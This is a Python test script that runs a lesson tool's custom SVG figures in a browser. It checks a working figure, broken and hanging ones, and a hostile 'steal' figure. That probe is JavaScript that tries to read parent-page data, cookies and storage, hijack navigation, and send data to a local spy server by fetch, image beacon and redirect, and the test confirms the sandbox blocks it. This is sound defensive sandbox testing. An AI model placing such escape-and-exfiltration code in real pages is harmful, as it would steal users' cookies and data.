"""Custom figures: a good one, broken ones, one that hangs, and one that tries to get out."""

import json, os, subprocess, sys, time, tempfile, threading, http.server
from pathlib import Path
from common import SHOTS, T, launch, ok, two_machines

hits = []


class H(http.server.BaseHTTPRequestHandler):
    def do_GET(s):
        hits.append(s.path)
        s.send_response(200)
        s.send_header("access-control-allow-origin", "*")
        s.end_headers()
        s.wfile.write(b"x")

    do_POST = do_GET

    def log_message(s, *a):
        pass


spy = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
P = spy.server_address[1]
threading.Thread(target=spy.serve_forever, daemon=True).start()
root = Path(tempfile.mkdtemp())
a, _ = two_machines(root)
env = {**os.environ, "XDG_CACHE_HOME": str(root / "c"), "USER": "zelda"}


def tool(*x, text=None):
    return subprocess.run(
        [sys.executable, T, "--data-dir", str(a), "--session", "one", *x], capture_output=True, text=True, env=env, input=text
    )


def show(r):
    print("   ", (r.stdout + r.stderr).strip()[:300].replace("\n", "\n     "))


def bg(*x):
    out = {}
    t = threading.Thread(target=lambda: out.update(r=tool(*x)))
    t.start()
    return lambda: (t.join(40), out["r"])[1]


GOOD = """const { html, useState, ink } = Primer
Primer.figure(function ({ data, still, open }) {
  const [n, setN] = useState(data.start)
  return html`<svg viewBox="0 0 700 300" role="img" aria-label=${`${n} of ${data.most}`}>
    <rect width="700" height="300" fill=${ink.room} rx="20" />
    ${Array.from({ length: data.most }, (_, i) => html`<circle key=${i} cx=${60 + i * 80} cy="120" r="30" fill=${i < n ? ink.light : ink.block} />`)}
    <text x="40" y="250" font-size="24" fill=${ink.words}>${n} of ${data.most} lit</text>
    ${!still && html`<g role="button" tabIndex="0" aria-label="Light another" onClick=${() => setN((n + 1) % (data.most + 1))}><rect x="500" y="215" width="170" height="50" rx="16" fill=${ink.yours} /><text x="585" y="247" text-anchor="middle" font-size="19" fill=${ink.table}>Light another</text></g>`}
  </svg>`
})
"""
STEAL = """const out={};const t=(k,f)=>{try{const v=f();out[k]='GOT '+v}catch(e){out[k]='blocked'}}
t('parent page',()=>parent.document.title);t('storage',()=>localStorage.length);t('cookie',()=>document.cookie);t('top',()=>{top.location='http://127.0.0.1:%d/top';return 1});t('popup',()=>open('http://127.0.0.1:%d/popup').closed)
fetch('http://127.0.0.1:%d/fetch').catch(()=>{});new Image().src='http://127.0.0.1:%d/img';try{navigator.sendBeacon('http://127.0.0.1:%d/beacon','x')}catch{};fetch('http://'+document.referrer).catch(()=>{});
setTimeout(()=>{location.href='http://127.0.0.1:%d/selfnav?stolen=1'},3000)
Primer.figure(()=>Primer.html`<svg viewBox="0 0 700 200"><text y="40" font-size="20" fill="#fff">${JSON.stringify(out)}</text></svg>`)""" % (
    (P,) * 6
)
p = subprocess.Popen(
    [sys.executable, T, "--data-dir", str(a), "--session", "one", "serve", "--domain", "x", "--title", "Placeholder"],
    stdout=subprocess.PIPE,
    stderr=subprocess.PIPE,
    text=True,
    env=env,
)
u = p.stdout.readline().split()[1]
f = Path(p.stdout.readline().split(" ", 1)[1].strip())
fg = f / "figures"
fg.mkdir()
try:
    with launch() as b:
        pass
        pg = b.new_page(viewport={"width": 1440, "height": 900})
        er = []
        pg.on("pageerror", lambda e: er.append(str(e)))
        pg.on("console", lambda m: m.type == "error" and print("      console:", m.text[:170]))
        (fg / "dots.js").write_text(GOOD)
        r = tool("try", "dots")
        show(r)
        ok("no page open is said plainly", "UNTRIED" in r.stdout)
        pg.goto(u)
        time.sleep(0.5)
        tool(
            "send", json.dumps({"type": "stop", "id": "s1", "prompt": "Placeholder while something is built?"}), "--timeout", "0"
        )
        w = bg("wait")
        time.sleep(0.5)
        t0 = time.time()
        r = tool("try", "dots", "--data", '{"start":2,"most":6}')
        show(r)
        ok(f"a good one draws ({time.time()-t0:.1f}s)", r.returncode == 0)
        r = w()
        show(r)
        ok("the waiting session is woken", "FIGURE READY" in r.stdout)
        pg.get_by_label("Your reply").fill("half a thought")
        r = tool(
            "send",
            json.dumps(
                {
                    "type": "figure",
                    "id": "dots",
                    "title": "A figure built on the spot",
                    "caption": "It arrived while you were typing.",
                    "draw": {
                        "kind": "custom",
                        "says": "Six lights, two lit",
                        "data": {"start": 2, "most": 6},
                        "table": [["Lit", "Most"], [2, 6]],
                    },
                }
            ),
        )
        show(r)
        fr = pg.frame_locator(".figure iframe")
        fr.get_by_text("2 of 6 lit").wait_for(timeout=8000)
        time.sleep(0.3)
        pg.screenshot(path=f"{SHOTS}/c-good.png")
        ok("typing is untouched", pg.get_by_label("Your reply").input_value() == "half a thought")
        fr.get_by_role("button", name="Light another").click()
        ok("it responds", fr.get_by_text("3 of 6 lit").count() == 1)
        ok("question still open", pg.locator(".question.now").count() == 1)
        for name, code, why in (
            ("syntax", "Primer.figure(function({", ""),
            ("throws", "Primer.figure(()=>{throw new Error('bad math')})", "bad math"),
            ("nosvg", "Primer.figure(()=>Primer.html`<p>hi</p>`)", "no svg"),
            ("foreign", "Primer.figure(()=>Primer.html`<svg viewBox='0 0 9 9'><foreignObject/></svg>`)", "foreignObject"),
            ("loop", "Primer.figure(()=>{while(true){}})", "never ends"),
        ):
            (fg / f"{name}.js").write_text(code)
            t0 = time.time()
            r = tool("try", name)
            ok(f"{name} refused in {time.time()-t0:.1f}s: {r.stdout.strip()[:110]}", r.returncode == 1 and why in r.stdout)
        ok("page survived the loop", pg.evaluate("1+1") == 2)
        hits.clear()
        (fg / "steal.js").write_text(STEAL)
        r = tool(
            "send",
            json.dumps(
                {"type": "figure", "id": "steal", "title": "Tries to get out", "draw": {"kind": "custom", "says": "probe"}}
            ),
        )
        time.sleep(0.5)
        print("    probe:", pg.frame_locator(".figure iframe").locator("text").text_content(timeout=5000))
        time.sleep(14)
        ok(f"nothing got out: {hits}", not hits)
        print("    panel:", pg.locator(".figure").inner_text()[:120].replace("\n", " | "))
        ok("page is still ours", pg.url.startswith(u.split("#")[0]))
        (fg / "late.js").write_text(
            GOOD.replace("setN((n + 1)", "{while(true){}} setN((n + 1)").replace(
                "() => {while(true){}} setN((n + 1) % (data.most + 1))", "() => { while (true) {} }"
            )
        )
        tool(
            "send",
            json.dumps(
                {
                    "type": "figure",
                    "id": "late",
                    "title": "Hangs when clicked",
                    "draw": {"kind": "custom", "says": "hangs", "data": {"start": 1, "most": 3}},
                }
            ),
        )
        fr.get_by_role("button", name="Light another").wait_for()
        try:
            fr.get_by_role("button", name="Light another").click(no_wait_after=True, timeout=1500)
        except Exception:
            pass
        pg.get_by_label("Your reply").fill("still typing")
        pg.get_by_text("stopped answering").wait_for(timeout=16000)
        ok("a hung figure is closed, the lesson carries on", pg.get_by_label("Your reply").input_value() == "still typing")
        h = pg.evaluate("fetch('http://x.localhost:'+location.port+'/').then(()=>'reached',()=>'refused')")
        ok("frame address serves nothing else: " + h, h == "refused")
        r = tool("keep", "dots", "--name", "Lit dots", "--about", "Counts things up to a limit")
        show(r)
        show(tool("library"))
        r = tool("use", "lit-dots", "--as", "again")
        show(r)
        ok("copied into the lesson", (fg / "again.js").exists())
        r = tool("offer", "lit-dots")
        ok(
            "offer shows all and finds nothing personal",
            "Counts things" in r.stdout and "nothing in it looks personal" in r.stdout,
        )
        ab = a / "figures/lit-dots/about.json"
        ab.write_text(ab.read_text().replace("Counts", "Zelda counts"))
        r = tool("offer", "lit-dots")
        ok(
            "a name is caught",
            r.returncode == 1 and "Zelda" not in r.stdout.split("LOOKS")[1][:0] + "" and "LOOKS PERSONAL" in r.stdout,
        )
        time.sleep(0.5)
        ok("stills on disk", (fg / "dots.svg").exists() and "A figure built on the spot" in (fg / "dots.svg").read_text())
        ok("no errors on the page", er == ["Unexpected end of input"]) or print(er)
        q = b.new_page(viewport={"width": 772, "height": 520})
        q.goto("file://" + str(fg / "dots.svg"))
        q.screenshot(path=f"{SHOTS}/c-still.png")
finally:
    p.terminate()
    print(p.communicate())
